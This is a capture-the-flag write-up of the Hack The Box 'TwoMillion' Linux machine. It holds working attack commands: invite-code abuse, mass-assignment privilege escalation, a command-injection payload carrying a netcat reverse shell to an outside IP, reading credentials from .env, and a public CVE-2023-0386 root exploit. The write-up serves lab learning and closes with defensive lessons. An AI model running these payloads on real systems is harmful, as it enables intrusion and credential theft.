# TwoMillion

![TwoMillion](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux (Ubuntu) |
| **Difficulty** | Easy |
| **IP** | 10.129.229.66 |
| **Date** | 2026-12-15 |

TwoMillion recreates the old Hack The Box invite-code sign-up flow. The registration page ships an obfuscated JavaScript file that, once deobfuscated, points to an undocumented API used to mint invite codes — a short ROT13/Base64 chain that hands over a working invite. After registering, the hidden `/api/v1` route list exposes an admin section. A mass-assignment flaw in `PUT /api/v1/admin/settings/update` lets a normal user set `is_admin` on their own account, and the now-reachable `POST /api/v1/admin/vpn/generate` passes its `username` field straight into a shell command, giving unauthenticated **command injection** and a reverse shell as `www-data`. The application's `.env` leaks database credentials that are reused by the system user `admin` over SSH. Finally, an email in the admin's mailbox hints at an unpatched kernel, and **CVE-2023-0386** (OverlayFS/FUSE) escalates to root.

> **Attack path:** `2million.htb` → obfuscated `inviteapi.min.js` → ROT13 + Base64 API chain mints an invite code → register → mass assignment `PUT /api/v1/admin/settings/update` sets `is_admin` → admin-only `POST /api/v1/admin/vpn/generate` command injection → reverse shell as `www-data` → DB creds in `.env` reused for `admin` → SSH `admin` → OverlayFS/FUSE LPE (**CVE-2023-0386**) → root

## Enumeration

```bash
nmap -sS --open -Pn -p- -T5 10.129.229.66
nmap -sVC -p 22,80 10.129.229.66
```

![nmap scan](images/nmap.jpg)

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.9p1 (Ubuntu) |
| 80 | HTTP | nginx |

Port 80 does not follow the request and redirects to **`http://2million.htb/`**, so the hostname goes into `/etc/hosts`:

```
10.129.229.66   2million.htb
```

The site is a clone of the classic HTB landing page. Browsing around, the only gated feature is **`/invite`**, which asks for an invite code we do not have:

![/invite asks for a code](images/invite-page.jpg)

### Minting an invite code

The registration page (`/register`) loads two scripts. The interesting one is **`inviteapi.min.js`**, which is obfuscated. Pasting it into [de4js](https://thanhle.io.vn/de4js/) deobfuscates it and reveals two functions, `verifyInviteCode()` and `makeInviteCode()`, which call hidden API endpoints:

![deobfuscated inviteapi.min.js](images/inviteapi-js.jpg)

`makeInviteCode()` hits `POST /api/v1/invite/how/to/generate`. Calling it returns a response whose `data` field is **ROT13-encoded**; decoding it spells out the next step:

```bash
curl -sX POST http://2million.htb/api/v1/invite/how/to/generate | jq
```

![ROT13-decoded hint](images/rot13-decode.jpg)

> *"In order to generate the invite code, make a POST request to /api/v1/invite/generate."*

```bash
curl -sX POST http://2million.htb/api/v1/invite/generate | jq
```

![invite code generated](images/invite-generate.jpg)

The returned code is **Base64**-encoded; decoding it yields a usable invite code:

![Base64-decoded invite code](images/invite-code.jpg)

The code registers a new account, and we log in to the dashboard.

## Exploitation / Foothold

### Mapping the hidden API

Proxying the authenticated session through Burp and requesting **`GET /api/v1`** returns the full route list, including an **admin** section that a normal user should not be able to use:

![/api/v1 route list exposes the admin endpoints](images/api-endpoints.jpg)

```
GET  /api/v1/admin/auth              Check if user is admin
POST /api/v1/admin/vpn/generate      Generate VPN for specific user
PUT  /api/v1/admin/settings/update   Update user settings
```

`GET /api/v1/admin/auth` confirms we are **not** admin yet.

### Mass assignment → admin

`PUT /api/v1/admin/settings/update` accepts arbitrary account fields. Sending `is_admin` as a **string** is rejected (`"Variable is_admin needs to be either 0 or 1."`), but sending it as an **integer** is accepted and flips our own account to admin:

```bash
curl -X PUT http://2million.htb/api/v1/admin/settings/update \
     --cookie "PHPSESSID=<session>" \
     --header "Content-Type: application/json" \
     --data '{"email":"z0ra@z0ra.com","is_admin":1}'
# {"id":13,"username":"z0ra","is_admin":1}

curl http://2million.htb/api/v1/admin/auth --cookie "PHPSESSID=<session>"
# {"message":true}
```

![settings update sets is_admin and admin/auth confirms](images/make-admin.jpg)

### Command injection in VPN generation

With admin access, `POST /api/v1/admin/vpn/generate` becomes reachable. Its `username` parameter is concatenated into a shell command, so appending shell metacharacters executes arbitrary commands as the web user:

```bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate \
     --cookie "PHPSESSID=<session>" \
     --header "Content-Type: application/json" \
     --data '{"username":"test;id;"}'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![command injection runs id as www-data](images/command-injection.jpg)

`which nc` confirms netcat is present, so the injection carries a reverse shell back to a listener:

```bash
# attacker: nc -lvnp 9999
curl -X POST http://2million.htb/api/v1/admin/vpn/generate \
     --cookie "PHPSESSID=<session>" \
     --header "Content-Type: application/json" \
     --data '{"username":"test;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 10.10.15.251 9999 >/tmp/f;"}'
```

![reverse shell payload via command injection](images/reverse-shell.jpg)

The shell lands as `www-data`; upgrade it to a proper TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

### Credentials in .env → SSH as admin

The application root holds a `.env` file with the database credentials in cleartext:

```bash
cat /var/www/html/.env
# DB_HOST=127.0.0.1
# DB_DATABASE=htb_prod
# DB_USERNAME=admin
# DB_PASSWORD=SuperDuperPass123
```

![database credentials in .env](images/env-creds.jpg)

The password is reused by the system user **`admin`**, which authenticates over SSH for the user flag:

```bash
ssh admin@2million.htb      # password: SuperDuperPass123
cat ~/user.txt
```

![SSH as admin and the user flag](images/user-flag.jpg)

## Privilege Escalation

### CVE-2023-0386 — OverlayFS / FUSE LPE

`admin` has no `sudo` rights, but their mailbox spells out the intended path. An email from `ch4p` warns that the OS is behind on patches and specifically calls out an OverlayFS/FUSE kernel bug:

```bash
cat /var/mail/admin
```

![mail hinting at an OverlayFS/FUSE kernel CVE](images/mail-hint.jpg)

That points straight at **CVE-2023-0386**, a Linux kernel OverlayFS flaw where a file owned by root is copied up into an overlay with its SUID bit preserved, letting an unprivileged user execute it as root. Using a public PoC ([puckiestyle/CVE-2023-0386](https://github.com/puckiestyle/CVE-2023-0386)), build the exploit and run it in two shells.

Shell 1 — mount the malicious FUSE filesystem:

```bash
make all
./fuse ./ovlcap/lower ./gc
```

![building and running the FUSE helper](images/exploit-build.jpg)

Shell 2 — trigger the copy-up and drop into a root shell:

```bash
./exp
whoami        # root
cat /root/root.txt
```

![root shell and root flag via CVE-2023-0386](images/root-flag.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `/home/admin/user.txt` |
| Root | `/root/root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- **Client-side code is attack surface.** Minified and "obfuscated" JavaScript is trivially reversible; `inviteapi.min.js` handed over the exact API calls needed to bypass the invite wall.
- **Encoding is not security.** The invite flow leaned on ROT13 and Base64 — obscurity, not protection — and the whole gate fell to a couple of `curl` requests.
- **Never trust the client to say who is admin.** `PUT /admin/settings/update` let a normal account set `is_admin` on itself; privileged fields must be filtered server-side (mass-assignment protection).
- **Validate and parameterize every input.** The `username` field flowed into a shell command — classic OS command injection from building commands by string concatenation.
- **Secrets in config files get reused.** The `.env` database password doubled as a real SSH login, turning a web foothold into a legitimate user session.
- **Patch the kernel.** A single unpatched OverlayFS/FUSE bug (CVE-2023-0386) was all that stood between an ordinary user and root.
